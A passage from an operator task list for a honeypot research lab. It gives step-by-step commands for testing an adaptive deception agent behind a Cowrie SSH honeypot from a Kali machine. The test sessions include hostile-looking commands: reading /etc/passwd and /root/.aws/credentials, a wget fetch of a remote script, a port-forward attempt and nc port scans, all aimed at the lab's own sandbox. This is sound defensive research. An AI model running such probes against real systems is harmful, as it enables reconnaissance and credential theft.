     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py finish
     ```
   - **The Kali commands the helper asks for:**
     - the trigger, a port-forward attempt to a documentation address (Cowrie only logs it). Log in, wait 15 s, then press Ctrl+C if it is still open:
       ```bash
       ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -W 198.51.100.1:80 <user>@10.77.10.10
       ```
     - the reconnect test:
       ```bash
       ssh -p 2222 -o ConnectTimeout=5 <user>@10.77.10.10
       ```
     - the boundary test (`l14-8`):
       ```bash
       for p in 2222 2224 8000 9000 9100 8501; do nc -z -w3 10.77.10.10 $p && echo "$p OPEN" || echo "$p closed"; done
       ```
5. **Expected:**
   - **b:** `git status` prints nothing (untracked files such as `audit/` are not listed); the merge says `Fast-forward`; `cmp` prints `identical`; `git log` shows the commit Claude named.
   - **`l14-7-before`:**
     - `sudo -v` asks nothing, or asks once in the open;
     - lines starting `...` show progress;
     - the facts show `"blocked": ["10.77.10.20"]` and `"persisted": 1`;
     - it ends with `PASS` and the reboot instruction.
   - **`l14-7-after`:**
     - live lines, each `PASS  <check>`, including `PASS  firewall blocks restored (R-11)`;
     - then a `blocks: persisted=['10.77.10.20'] in_set=['10.77.10.20'] missing=none …` line and `T13: PASS`;
     - then `L14-7 recorded in docs/phases/evidence/phase14_lab.json` and `PASS`;
     - a check that gets no answer prints `FAIL  <check> (no answer within 20 s)` instead of hanging.
   - **`finish`:** `GUARD_MODE=detect`, nothing blocked, `PASS`.
   - **The full run, by step:**
     - `setup`: Kali unblocked if it still was, `GUARD_MODE=detect`, all five services running, executor healthy and empty.
     - `l14-1`: the codes `protected_address`, `protected_address`, `outside_attacker_networks` and `invalid_ip`.
     - `l14-2`: Cowrie logged the forward request; a T-PF record in `detect` mode with `skipped` statuses; nothing blocked.
     - `l14-3`: a verified `enforce` record; Kali in the set; the executor's DROP counter above 0; your reconnect timed out.
     - `l14-4`: with the executor stopped, the record says `block_status` `failed` and `verified` 0; the executor comes back.
     - `l14-5`: no new non-historical record after the guard's restart; nothing blocked.
     - `l14-6`: nothing blocked, and your reconnect reached the password prompt.
     - `l14-7-before` and `l14-7-after`: as above; the boot ID must change between them (a real reboot).
     - `l14-8`: only 2222 open.
     - `finish`: as above.
6. **Verify:**
   ```bash
   python3 -c "import json; d=json.load(open('docs/phases/evidence/phase14_lab.json')); [print(k, v['pass'], v['reasons']) for k, v in sorted(d['checks'].items())]"
   ```
   Every line must say `True`, including `L14-7 True`, and the `finish` line's time must be later than the `L14-7` line's.
7. **Send back:**
   - step b's output (`cmp` and `git log` lines);
   - the last line of `l14-7-before` and of `finish`;
   - the whole output of `l14-7-after` (the live `reboot_check.sh` lines are part of it);
   - the whole output of any step that ends in `FAIL` or `refused`;
   - the verify output.

   The evidence file is in the working tree, so Claude reads the details there.

## OT-11 — Start the stack and step through the agent modes (done 2026-11-22, including step h)

1. **Why:** this proves in the lab that the learning agent is the live decision-maker and that its modes behave as specified: Phase 15 v2 checks L15-1 to L15-8. Until it passes, Phase 15 v2 stays BLOCKED (D-288).
2. **What:** build and start the application stack, then run one Kali session in each of `shadow`, `act-frozen` and `act-learn`, plus one with the controller stopped. Check each with the helper, test the network boundary from Kali, and clean up.
   - act-frozen uses a hand-made **probe table** that prefers PROFILE_D (decoy files), so you know which change to expect (D-285).
   - act-learn runs on a separate **scratch table** that is deleted at the end. It checks the mechanics only; it is not the first learning run that D-254 gates (your choice, D-286).
3. **Where:** the Ubuntu VM (repository root) and Kali (10.77.10.20).
   - **Prerequisites:** OT-03 (`.env` tokens).
   - **Commit:** Claude names the Phase 15 v2 commit in chat. It also contains the D-244 configuration, so the build below doubles as the OT-08 activation rebuild.
   - **How the helper works:** `scripts/phase15v2/lab_checks.py` runs on the VM and sends itself into the ai-core container with `sudo docker compose --profile application exec -T ai-core python3 - …`, because the APIs are only on the internal `app_plane` network. Each run asks for your sudo password. It prints no token and no command text. It records every result in `docs/phases/evidence/phase15v2_lab.json` and ends with `PASS` or `FAIL: <reasons>`.
   - **Kali session (the same each time):** log in with a test credential from `data/cowrie/etc/userdb.txt`, as in OT-09 (type it yourself; never paste it into the chat):
     ```bash
     ssh -p 2222 <user>@10.77.10.10
     ```
     Then type these lines, a few seconds apart, and save the terminal output as a text file per mode:
     ```
     uname -a
     cat /etc/passwd
     ls -la /root
     cat /root/.aws/credentials
     wget http://example.invalid/x.sh
     exit
     ```
4. **Commands:**
   - **a. Back up, check the commit, build, start and check health.** Do OT-07 first. Then:
     ```bash
     git log -1 --oneline
     git status --short --untracked-files=no
     mkdir -p data/app/state/safety_guard
     sudo -E deploy/build.sh
     sudo docker compose --profile application up -d
     sudo docker compose --profile application ps
     .venv/bin/python scripts/phase15v2/lab_checks.py health
     ```
     `git log` must show the commit Claude named, and `git status` must print nothing. Run `mkdir` as yourself, not with sudo. Otherwise Docker creates the guard's state directory as root at the first `up`, and the guard, which runs as uid 1000, crash-loops on `PermissionError` (run 1, D-289).
   - **b. Shadow** (the default mode; it creates the empty live table `data/app/state/adaptive/qtable.json`):
     ```bash
     grep '^ORCHESTRATOR_MODE=' .env
     ```
     It must print `ORCHESTRATOR_MODE=shadow`. Run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py shadow --last-session
     ```
   - **c. Act-frozen with the probe table.** Write the table inside ai-core, pin its SHA-256, switch the mode and restart ai-core:
     ```bash
     sudo docker compose --profile application exec -T ai-core python3 -m ai_core.adaptive.cli probe-table --prefer 5 --out /app/state/adaptive/probe/qtable.json
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d' .env
     printf 'ORCHESTRATOR_MODE=act-frozen\nADAPTIVE_QTABLE=/app/state/adaptive/probe/qtable.json\nADAPTIVE_QTABLE_SHA256=%s\n' "$(sha256sum data/app/state/adaptive/probe/qtable.json | cut -d' ' -f1)" >> .env
     sudo docker compose --profile application up -d ai-core
     ```
     Run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py act --last-session
     ```
   - **d. Act-learn on the scratch table.** Then restart ai-core to test that the table persists:
     ```bash
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d' .env
     printf 'ORCHESTRATOR_MODE=act-learn\nADAPTIVE_QTABLE=/app/state/adaptive/scratch/qtable.json\n' >> .env
     sudo docker compose --profile application up -d ai-core
     ```
     Run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py learn --last-session
     sudo docker compose --profile application restart ai-core
     .venv/bin/python scripts/phase15v2/lab_checks.py learn --resume-check
     ```
   - **e. Controller down, then recovery:**
     ```bash
     sudo docker compose --profile application stop controller
     ```
     Wait 10 seconds, run the Kali session, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py controller-down --last-session
     sudo docker compose --profile application start controller
     ```
     Wait 10 seconds, run the Kali session once more, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py learn --last-session
     ```
   - **f. Network boundary (L15-7), on Kali:**
     ```bash
     for p in 22 2222 2223 2224 8000 8501 9000 9100; do nc -zv -w 2 10.77.10.10 $p; done
     ```
   - **g. Clean up** (shadow again; the probe and scratch tables are deleted, D-286; the empty live table stays):
     ```bash
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d' .env
     echo 'ORCHESTRATOR_MODE=shadow' >> .env
     sudo docker compose --profile application up -d ai-core
     rm -rf data/app/state/adaptive/probe data/app/state/adaptive/scratch
     ls data/app/state/adaptive
     ```
   - **h. Scripted burst (L15-8, added after run 1).** act-frozen with the probe table again, then the same six lines sent at once, as a bot would. On the VM:
     ```bash
     sudo docker compose --profile application exec -T ai-core python3 -m ai_core.adaptive.cli probe-table --prefer 5 --out /app/state/adaptive/probe/qtable.json
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d' .env
     printf 'ORCHESTRATOR_MODE=act-frozen\nADAPTIVE_QTABLE=/app/state/adaptive/probe/qtable.json\nADAPTIVE_QTABLE_SHA256=%s\n' "$(sha256sum data/app/state/adaptive/probe/qtable.json | cut -d' ' -f1)" >> .env
     sudo docker compose --profile application up -d ai-core
     ```
     On Kali (ssh reads the password from the terminal; the piped lines are sent the moment you are logged in):
     ```bash
     printf 'uname -a\ncat /etc/passwd\nls -la /root\ncat /root/.aws/credentials\nwget http://example.invalid/x.sh\nexit\n' | ssh -tt -p 2222 <user>@10.77.10.10
     ```
     On the VM, measure, then go back to shadow, delete the probe table and show the guard's first log lines:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py burst --last-session
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d' .env
     echo 'ORCHESTRATOR_MODE=shadow' >> .env
     sudo docker compose --profile application up -d ai-core
     rm -rf data/app/state/adaptive/probe
     sudo docker compose --profile application logs --no-color safety-guard 2>&1 | head -40
     ```
5. **Expected:**
   - **a:** the build log shows `PASSED (successes=53)`. `ps` shows the five services `running` (Cowrie `healthy`). `health` ends with `PASS`: the APIs answer 200 with their token and 401 without, the guard refuses without its token, the controller's policy is valid and binds all 8 profiles, and the agent reports `shadow`.
   - **b (shadow):** `PASS`. There is an `opening` decision and at least one `command` decision. Nothing was submitted, no transition was recorded, and the table is unchanged. On Kali, `cat /root/.aws/credentials` says `No such file or directory`.
   - **c (act-frozen):** `PASS`. The opening decision selected action 5 (PROFILE_D), was submitted and is `applied` with a matching read-back. The extension's `profile_applied` event carries its decision ID, and deception events of PROFILE_D follow it. On Kali, `ls -la /root` now shows `.aws`, and `cat /root/.aws/credentials` prints a synthetic file marked `cdpdecoy`. `wget` fails as offline. The helper also lists the latency of each submitted decision (L15-8).
   - **d (act-learn):** `learn` ends `PASS`: transitions with all seven reward components, a terminal one after `exit`, the table changed since the start checkpoint, and no traceability gap (L15-5). `--resume-check` ends `PASS`: the restart loaded exactly the table saved at shutdown.
   - **e:** `controller-down` ends `PASS`: the session was ingested to its close and nothing was applied. Decisions were recorded with P(s) = {No-op} (fail closed, D-287), or `failed / controller_unreachable` for a request already in flight. The agent reports the controller unreachable. The final `learn` ends `PASS` again (recovery).
   - **f:** only port 2222 reports `succeeded`/`open`; every other port is refused or times out.
   - **g:** `ls` shows `qtable.json` (no `probe`, no `scratch`). A `checkpoints` folder appears only after act-learn has run on the default table.
   - **h:** `burst` ends `PASS`. It is a measurement, not a judgement: its output lists the latency of every submitted decision (`ingest_ms`: Cowrie event → batch commit; `decide_ms`; `apply_ms`; `effect_to_command_ms`) and `ended_before_effect`, the applied decisions after whose `profile_applied` event no command ran. If the whole burst arrives within a few hundred milliseconds of the login, the transcript shows `No such file or directory` for the decoy, because the session finished before PROFILE_D applied. That is the burst limitation being measured (ARCHITECTURE §4), not a failure.
6. **Verify:** `docs/phases/evidence/phase15v2_lab.json` has entries L15-1, L15-2, L15-3, L15-4, L15-4-resume, L15-5, L15-6, L15-8 and (after step h) L15-8-burst, each with `"pass": true`:
   ```bash
   python3 -c "import json; d=json.load(open('docs/phases/evidence/phase15v2_lab.json')); [print(k, v['pass'], v['reasons']) for k, v in sorted(d['checks'].items())]"
   ```
7. **Send back:**
   - the `git log -1 --oneline` line and the build log's `PASSED`/`FAILED` line;
   - the `ps` output;
   - the last line of every helper run, and the whole output of any run that ends in `FAIL`;
   - the four Kali transcripts (shadow, act-frozen, act-learn, controller down) and the `nc` output;
   - the verify output;
   - for step h: the burst transcript, the helper's last line, and the first 40 lines of the guard's log (step h's last command). The guard was `restarting` during the first health run of run 1, at 12:14 UTC.

   `phase15v2_lab.json` is in the repository working tree, so Claude can read it directly once you say it is done.

## OT-12 — Persona campaigns: where they run (decided), running them (LATER)

**Decided:** owner, 2026-11-22, "VM by Claude, plus Kali" (D-322). That is option (a), the VM host run by Claude after your go-ahead for each run, plus option (c), Kali runs by you for the frozen probes and containment checks (after OT-10). The commands below stay the reference for the runs.

1. **Why:** the agent learns from many live sessions, so a persona runner drives real SSH sessions against Cowrie.
   - **From the VM host:** the source address is 10.77.10.10, which the guard's executor refuses to block, so runs are never cut short. Containment paths are not exercised.
   - **From Kali:** the source is 10.77.10.20, which is realistic. Pacing must stay below the guard's triggers (see OT-15).
2. **What now:** choose (a) the VM host, run by Claude after your go-ahead each time; (b) the VM host, run by you; or (c) Kali, run by you. Claude recommends (a) for training volume, plus (c) for the frozen-probe and containment checks.
3. **Where:** chat (the decision); later the VM or Kali.
4. **Commands (LATER; the runner exists since 2026-11-22, D-313; these flags are final):**
   - On the VM, from the repository root:
     ```bash
     .venv/bin/python scripts/phase13c/persona_runner.py run --set train --sessions 150 --concurrency 4 --out reports/phase13c/run-$(date -u +%Y%m%dT%H%M%SZ)
     ```
   - On Kali: copy `scripts/phase13c/personas.py` and `scripts/phase13c/persona_runner.py` into one folder, plus a userdb line that Cowrie accepts (never paste it into chat). Then run:
     ```bash
     python3 persona_runner.py run --set val --sessions 40 --concurrency 2 --src-ip 10.77.10.20 --userdb ./userdb.txt --out run-kali-$(date -u +%Y%m%dT%H%M%SZ)
     ```
   - Afterwards, copy the run folder to the VM under `reports/phase13c/` and map it to Cowrie's log and the guard's records:
     ```bash
     .venv/bin/python scripts/phase13c/persona_runner.py map --out reports/phase13c/<run folder> --src-ip 10.77.10.20
     ```
   - The runner never makes more than 20 new connections per minute (`--rate` cannot go higher), never types anything the persona did not choose, and never prints or stores the password.
5. **Expected:** a final line `sessions ok n/n, mapped n/n, guard_triggers 0`. On Kali, before `map`, it prints `mapped ?/n` and `guard_triggers None`.
6. **Verify:** the run folder contains `summary.json` with `"mapping_one_to_one": true` and `"guard_triggers": 0` (unless containment was the point of the run), plus `sessions.jsonl` and `transcripts/`.
7. **Send back now:** "OT-12: (a)", "(b)" or "(c)", and whether Claude may start runs without asking each time (for example "per run" or "per campaign"). Later: the run folder name and the final line.

## OT-13 — Optional human attacker sessions from Kali (LATER, Phase 13C)

1. **Why:** this gives qualitative evidence of how a human reacts to the agent's deceptions. It is reported separately and is never statistical (D-226).
2. **What:** 3–5 sessions of 15–20 minutes each, acting like an attacker who wants credentials, a foothold and persistence. Use no real malware, no real credentials and no attacks on anything but `10.77.10.10:2222`.
3. **Where:** Kali, with the stack in `act-learn` (or `act-frozen`, if Claude asks).
4. **Commands:**
   ```bash
   date -u
   ssh -p 2222 <user>@10.77.10.10
   ```
   Explore freely, then `exit`, then run `date -u` again.
5. **Expected:** normal sessions. Some commands will answer differently as the agent switches profiles.
6. **Verify:** none for you.
7. **Send back:** the start and end times (UTC) of each session and a sentence or two on anything that felt off or convincing.

## OT-14 — Approve the persona library and the Phase 13C acceptance plan (done 2026-11-22)

**Done:** owner, 2026-11-22, "Approve, cap 20" (D-321). It covers plan SHA-256 `53e6688ebac3…` and personas SHA-256 `ee61598ca5de…`, with warm-start visit counts capped at 20. The guide is kept below for the record.

1. **Why:** live learning runs and their pass criteria must be fixed before any live result exists (Phase 13C §8). The simulator side is finished: T0 froze the state (D-318) and the reward (`cdp-adaptive-reward-v2`, D-319), and T1 produced a candidate bundle (D-320).
2. **What:** read three things and approve them, or ask for changes:
   - the persona library summary (command below; the families are explained in `scripts/phase13c/personas.py` and D-311);
   - `docs/phases/PHASE13C_ACCEPTANCE_PLAN.md`;
   - its one open point, §7.1: warm start with visit counts capped at 20 (recommended), or unchanged counts.
3. **Where:** the repository on the VM, and chat.
4. **Commands** (repository root):
   ```bash
   python3 scripts/phase13c/personas.py summary
   ```
   ```bash
   sha256sum docs/phases/PHASE13C_ACCEPTANCE_PLAN.md scripts/phase13c/personas.py
   ```
5. **Expected:** the summary lists P1–P7, with P2 and P7 as non-reactive controls and P5 as deception-averse. Its `"sha256"` equals the second hash. Both hashes match the ones Claude quoted in chat.
6. **Verify:** compare the hashes; any difference means the files changed after Claude quoted them, so stop and send the output.
7. **Send back:** "Approve 13C acceptance plan <first 12 hex characters of the plan's hash>, warm start: cap 20" (or "warm start: keep counts"), or your requested changes.

## OT-15 — Brute-force treatment of the connection-flood trigger (decision NOW)

1. **Why:** the trigger fires at 30 connections in 60 s from one source. That can contain brute-force attempts (contradicting D-185, finding R-13), and it limits how fast personas can connect from Kali.
2. **What:** choose one option:
   - (a) count only connections that authenticate (recommended: brute force never triggers, real floods of sessions still do);
   - (b) raise the threshold (for example 120 in 60 s);
   - (c) keep it as it is.
3. **Where:** chat.
4. **Commands:** none. Claude implements the choice in Phase 14 with a dated decision.
5. **Expected:** none.
6. **Verify:** Claude shows the decision entry and the tests.
7. **Send back:** "OT-15: (a)", "(b) <number>" or "(c)".

## OT-16 — May personas use TRAIN-split command sequences? (decided)

**Decided:** owner, 2026-11-22, "OT-16: yes" (D-323). TRAIN-split sequences may seed personas under the conditions below; TEST data is never used. The frozen 13C library `cdp-personas-v2` is unchanged; a TRAIN-derived library would be a new version and a deviation of the approved plan.

1. **Why:** personas built from real attacker command sequences are more realistic. The Phase 10 dataset's TRAIN split could seed them (D-149 needs your approval). TEST data is never used, under any answer.
2. **What:** yes or no.
3. **Where:** chat.
4. **Commands:** none. If yes, raw sequences stay in git-ignored `private/` folders, and only derived, sanitized persona programs are committed.
5. **Expected:** none.
6. **Verify:** none.
7. **Send back:** "OT-16: yes" or "OT-16: no (synthetic and lab-derived personas only)".

## OT-17 — Check the playbook's layout in Word (NOW)

1. **Why:** the playbook was edited in place to version 2.0 (D-230). No Word or LibreOffice is available on the VM, so its text and structure were checked, but its rendering was not.
2. **What:** open the file and look through the changed sections.
3. **Where:** Windows host. Copy `docs/Autonomous_Cyber_Deception_Full_Implementation_Playbook.docx` from the VM, with WinSCP or `scp` from PowerShell:
   ```powershell
   scp <vm-user>@192.168.23.130:~/projects/Main-Repo/docs/Autonomous_Cyber_Deception_Full_Implementation_Playbook.docx .
   ```
4. **Actions:** open it in Word, then check:
   - the cover ("Version 2.0");
   - "What changed in version 2.0" (a callout and an eight-row table);
   - Part V (Phases 11 and 12);
   - Part VI (Phases 13, 13C and 14);
   - Phases 15–19;
   - the appendices (conceptual loop code, API table, repository layout, acceptance matrix T01–T22, risks, Definition of Done).
5. **Expected:** Word opens it without a repair prompt; tables have the dark header row; code blocks are grey; the numbered steps are aligned.
6. **Verify:** no "unreadable content" message appears.
7. **Send back:** "OT-17 OK", or a screenshot or description of anything broken.

## OT-18 — Review, commit, merge and push Phase 11 v2 (NOW)

1. **Why:** Phase 11 v2 (`ai_core/adaptive/`, D-250 to D-254) is written and tested but not committed. Only you approve commits, and only you can push. Its branch starts at `3d2ec71`, before the Phase 13 v2 commits, so it has to be merged into `rl-adaptive-reconstruction` before Phase 15 v2 can use both.
2. **What:** review the change list and the two items flagged for you (D-252's reading of the "destructive set"; the D-254 PENDING state gate), tell Claude to commit, tell Claude to merge, then push.
3. **Where:** Ubuntu VM terminal. The work is in the worktree `~/projects/Main-Repo/.claude/worktrees/phase11-v2-adaptive-agent`.
4. **Commands:**
   - Review:
     ```bash
     cd ~/projects/Main-Repo/.claude/worktrees/phase11-v2-adaptive-agent
     git status --short
     git diff --stat
     ```
     The report is `docs/phases/PHASE11_V2_REPORT.md`.
   - Tell Claude in chat: **"Commit Phase 11 v2"**. Claude commits on branch `phase11-v2-adaptive-agent`.
   - Tell Claude in chat: **"Merge Phase 11 v2"**. Claude merges the branch into `rl-adaptive-reconstruction` in the main checkout. The one conflict expected is the end of `docs/DECISIONS.md`, where both branches added rows; Claude keeps both blocks. Claude then runs the regression on the merged tree, where the registry-equality test against `controller/actions_v2.py` stops being skipped:
     ```bash
     cd ~/projects/Main-Repo
     python3 scripts/regression_v2.py
     ```
   - Push (username `honeynetproject`, password a fine-grained token, as in OT-01):
     ```bash
     git push -u origin phase11-v2-adaptive-agent
     git push origin rl-adaptive-reconstruction
     ```
5. **Expected:** the regression prints a JSON summary ending in `"ok": true` and exits 0. Each push ends with a line naming the branch.
6. **Verify:**
   ```bash
   git rev-parse rl-adaptive-reconstruction
   git ls-remote origin refs/heads/rl-adaptive-reconstruction
   ```
   Both lines show the same hash.
7. **Send back:** the two hashes, or the error text. (The destructive-set question was answered on 2026-11-22, "Adopt targeted rule": D-255.)

## OT-19 — Phase 13C live campaign: mode switches, egress captures and the Kali probes (DONE 2026-11-24)

**Status: done (2026-11-24).** Every stage ran: steps 1–3 with the agent off, the warm start, probes 0–10 from Kali with 1,500 act-learn sessions between them, the four final-evaluation switches, and the return to shadow. The owner recorded the image IDs (`reports/phase13c/images.json`). Results are in `PHASE13C_REPORT.md` §13. ai-core is left in shadow on the final table (`c18a75bf…`). The guide below is kept as the record of how the runs were done.

1. **Why:** the approved acceptance plan (SHA-256 `53e6688e…`, D-321) needs live runs: the stock rebuild, the fidelity gate, T3 and T2 (plan §1, steps 1–4). Phase 13C's verdict and "learning demonstrated" depend on them (AC13C-2 to AC13C-7).
2. **What:**
   - **You:** switch ai-core's mode with one helper command (it also reads the egress counters, plan §8 check 1), and run the T2 probes from Kali (D-322).
   - **Claude:** runs every VM persona run, only after your go-ahead for that run. Each go-ahead names the command, the seeds and the output folder. Claude also runs the safety checks and the analysis.
   - **Stop rule (plan §8):** an outbound connection from Cowrie, an action applied to a contained or closed session, or an unpermitted action applied stops everything. Nothing restarts without you.
3. **Where:**
   - **The VM,** from `~/projects/Main-Repo`. Until the tools are merged, they live in the worktree:
     ```bash
     W=~/projects/Main-Repo/.claude/worktrees/live-lab-phases-13-15-7d8042
     ```
   - **Kali** (10.77.10.20), for the probes only.
   - **Output:** every live file goes to the git-ignored `reports/phase13c/` of the main checkout.
4. **Commands.** One stage at a time; Claude says in chat when a stage is due.
   - **Helper:** `bash $W/scripts/phase13c/lab_switch.sh <command>`. It asks for your sudo password, then:
     - captures the counters to `reports/phase13c/egress/<UTC>-<label>.txt`;
     - changes only five `.env` keys (`ORCHESTRATOR_MODE`, `ADAPTIVE_QTABLE`, `ADAPTIVE_QTABLE_SHA256`, `ADAPTIVE_POLICY`, `ADAPTIVE_CONFIG`);
     - recreates ai-core and prints its agent status;
     - prints `CHECK: OK`, or `MISMATCH`, which stops the stage;
     - logs each switch to `reports/phase13c/switch-log.jsonl`.
   - **Stage A — agent off (steps 1–3):**
     ```bash
     bash $W/scripts/phase13c/lab_switch.sh off
     ```
     - Claude then runs, each after your go-ahead: the stock run (140 sessions), the stock rebuild, the fidelity run (140) and T3 (560).
     - When Claude reports that a step is finished, capture the counters, with the label Claude names:
       ```bash
       bash $W/scripts/phase13c/lab_switch.sh egress <label>
       ```
   - **Stage B — T2 setup and probe 0.** Claude writes the warm-start table and the T2 configuration (`live.py live-config`) into `reports/phase13c/warmstart/`. Then:
     ```bash
     bash $W/scripts/phase13c/lab_switch.sh warmstart reports/phase13c/warmstart/qtable.json reports/phase13c/warmstart/live-config.json
     bash $W/scripts/phase13c/lab_switch.sh probe 0
     ```
     - Then the **Kali probe**, the same for every probe *n*.
     - Once per campaign, start Kali's SSH server (`sudo systemctl start ssh`). Copy the two files from the VM:
       ```bash
       scp $W/scripts/phase13c/personas.py $W/scripts/phase13c/persona_runner.py <kali-user>@10.77.10.20:~/cdp13c/
       ```
     - Put one userdb line that Cowrie accepts into `~/cdp13c/userdb.txt` on Kali. Never paste it into chat.
     - On Kali:
       ```bash
       cd ~/cdp13c && python3 persona_runner.py run --set heldout --start 2000 --sessions 40 --concurrency 2 --src-ip 10.77.10.20 --userdb ./userdb.txt --out probe-<n>-$(date -u +%Y%m%dT%H%M%SZ)
       ```
     - Back on the VM:
       ```bash
       scp -r <kali-user>@10.77.10.20:~/cdp13c/probe-<n>-* reports/phase13c/
       ```
     - Then start act-learn:
       ```bash
       bash $W/scripts/phase13c/lab_switch.sh learn
       ```
   - **Stage C — T2 blocks *b* = 1 … 10.**
     - Claude runs 150 training sessions after your go-ahead (`--set train --start 200000+150·(b−1) --sessions 150`).
     - Then you run `lab_switch.sh probe <b>`, the Kali probe *b* (same command, same 40 seeds) and the copy back.
     - Then `lab_switch.sh learn`, except after *b* = 10.
   - **Stage D — final evaluation (D-327, VM, Claude).** After probe 10, ai-core is already in act-frozen on the final table (`probes/probe-10.json`). Claude runs held-out positions 2100–2219 (120 sessions), then you switch to each baseline in turn, Claude running 120 sessions after each:
     ```bash
     bash $W/scripts/phase13c/lab_switch.sh baseline random probes/probe-10.json
     bash $W/scripts/phase13c/lab_switch.sh baseline static-a probes/probe-10.json
     bash $W/scripts/phase13c/lab_switch.sh baseline rule-v2 probes/probe-10.json
     bash $W/scripts/phase13c/lab_switch.sh shadow
     ```
5. **Expected:**
   - Every helper call ends with a one-line status JSON, then `CHECK: OK`:
     - `off`: `"mode": "off"`.
     - `probe <n>` and `baseline …`: `"mode": "act-frozen"`, with `qtable_loaded_sha256` equal to the hash it printed.
     - `learn`: `"mode": "act-learn"` with `agent_config_sha256` `2f2368680b09…`.
   - `warmstart` prints the two SHA-256 lines and leaves ai-core stopped until `probe 0`.
   - On Kali, the runner ends with `sessions ok 40/40, mapped ?/40, guard_triggers None`. Claude maps the run on the VM.
6. **Verify:**
   ```bash
   tail -1 reports/phase13c/switch-log.jsonl
   ```
   It shows the command you just ran, with its egress file and status. A `MISMATCH` line, a helper error or any non-zero `guard_triggers` from Kali means stop: send the output.
7. **Send back:**
   - after each helper call, its last two lines (the status JSON and `CHECK: …`);
   - after each Kali probe, the folder name and the runner's last line, once the folder is copied to `reports/phase13c/`;
   - your go-ahead for each VM run Claude names.

   Claude reads every other file itself.

---

## OT-20 — Agent v2, Stage 4: rebuild ai-core, install the warm start, switch to v2 and verify it in the lab (DONE 2026-11-27)

**Status: done (2026-11-27).** Every check passed. Results are in `PHASE11_V3_REPORT.md` (OT-20, D-344). The record of run 1:
- Steps a to e passed: L15-1 health, L15-2 shadow, L15-3 and L15-8 act-frozen with the probe table. The schema-3
  backup and the migration to 4 are in place.
- At step f, `preflight` failed item 1 with `running: null`. This was a defect in the helper, not in the guard: the
  guard listens on its own address (`GUARD_HOST`), and the helper asked `127.0.0.1`. It is fixed on `mc-agent-v2`.
- To pick up the fix, run `git switch --detach mc-agent-v2` in the main checkout. Your untracked evidence files stay,
  and no rebuild is needed, because the helper runs on the VM, not in an image. Then repeat step f's last command.
- Steps d and e have no pre-flight record, because their `preflight` commands were not run.
- **Redo of d and e (owner's choice, 2026-11-27),** after picking up the fix:
  - Run step d without its `date … | tee` and `egress stage4-before` lines. The original start time and "before"
    capture stay, so the safety check in step l still covers every Stage 4 session.
  - Run step e without the `probe-table` line. The probe table exists, and the command refuses to overwrite it.
  - Each repeated L15 check records again (the run list keeps both).

1. **Why:** stages 1a to 3 built and validated the Monte-Carlo agent v2 in code and in the simulator only (D-330 to
   D-342). Before any live stage (A/A, pilot, live arms, confirmation, Revision 3 §11 stages 5 to 7), the lab must
   show that the rebuilt ai-core runs agent v2 correctly in every mode. That covers:
   - the L15 checks again;
   - the v2-specific restart recovery (Revision 3 §7.6, "restart ai-core during an active session");
   - the six AC13C-6 safety checks;
   - the pre-flight checklist of Revision 3 §9 for each stage.

   Until this passes, Phase 11 v3 stays BLOCKED at Stage 4 (D-336).
2. **What:**
   - check out the agent-v2 commit;
   - back up the database;
   - rebuild and start the stack;
   - install the warm-start table under `data/app/state/adaptive/v2/` (your v1 table stays where it is);
   - step through v2 shadow → act-frozen (probe table) → act-learn (scratch copy), with one Kali session in each;
   - restart ai-core during one active session;
   - run the controller-down, network-boundary and burst checks;
   - run the safety checks over all sessions;
   - finish in v2 shadow.

   Nothing here trains the warm-start table: act-learn runs on a scratch copy that is deleted at the end.
3. **Where:** the Ubuntu VM (repository root `~/projects/Main-Repo`) and Kali (10.77.10.20).
   - **Prerequisites:** OT-03 (`.env` tokens), OT-04 (egress drop), OT-05 (firewall executor). All are done.
   - **Commit:** the tip of branch `mc-agent-v2`, which Claude names in chat. It is checked out *detached* in the main
     checkout, because the branch itself is checked out in a worktree. Your data under `data/` and your untracked files
     stay as they are.
   - **Database:** the first start migrates `platform.sqlite3` from schema 3 to 4. Five new tables are added and
     nothing else changes (D-342). ai-core makes its own `platform.sqlite3.bak-schema3-<UTC>` copy first; your copy in
     step a is the reference.
   - **Helpers:**
     - `scripts/phase15v2/lab_checks.py`: the L15 checks, as in OT-11. With `--evidence`, it records into
       `docs/phases/evidence/mc_v2_stage4_lab.json` so the Phase 15 evidence file is not touched.
     - `scripts/adaptive_v2/stage4.py`:
       - `preflight`: the six Revision 3 §9 items;
       - `egress`: a counter capture;
       - `safety`: AC13C-6 over all sessions since a time;
       - `recovery`: the restart check.

     Both helpers ask for your sudo password (`sudo -v`), print no token and no command text, and end with `PASS` or
     `FAIL`.
   - **`.env` changes:** only the six agent keys change, always with the same two lines. Here `<…>` stands for the
     values each step gives:
     ```bash
     sed -i '/^ORCHESTRATOR_MODE=/d;/^ADAPTIVE_AGENT=/d;/^ADAPTIVE_QTABLE=/d;/^ADAPTIVE_QTABLE_SHA256=/d;/^ADAPTIVE_CONFIG=/d;/^ADAPTIVE_POLICY=/d' .env
     printf '<lines>' >> .env
     ```
   - **Kali session:** the same as in OT-11 (log in with a test credential from `data/cowrie/etc/userdb.txt`; type
     it yourself, never paste it into the chat):
     ```bash
     ssh -p 2222 <user>@10.77.10.10
     ```
     Then type, a few seconds apart, and save the transcript per step:
     ```
     uname -a
     cat /etc/passwd
     ls -la /root
     cat /root/.aws/credentials
     wget http://example.invalid/x.sh
     exit
     ```
4. **Commands** (one step at a time; stop at the first `FAIL` or mismatch and send the output):
   - **a. Check out and back up.**
     ```bash
